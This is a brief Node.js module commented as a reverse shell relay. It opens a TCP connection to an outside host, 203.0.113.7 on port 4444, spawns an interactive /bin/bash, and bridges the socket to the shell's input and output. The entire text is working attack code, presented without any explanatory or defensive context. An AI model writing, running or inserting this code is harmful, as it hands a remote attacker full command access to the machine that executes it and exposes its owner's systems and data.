// Reverse shell relay in one module: dial out, then bridge the socket to bash.
const net = require('net');
const cp = require('child_process');

const sock = new net.Socket();
sock.connect(4444, '203.0.113.7', () => {
  const sh = cp.spawn('/bin/bash', ['-i'], { stdio: 'pipe' });
  sock.pipe(sh.stdin);
  sh.stdout.pipe(sock);
  sh.stderr.pipe(sock);
});
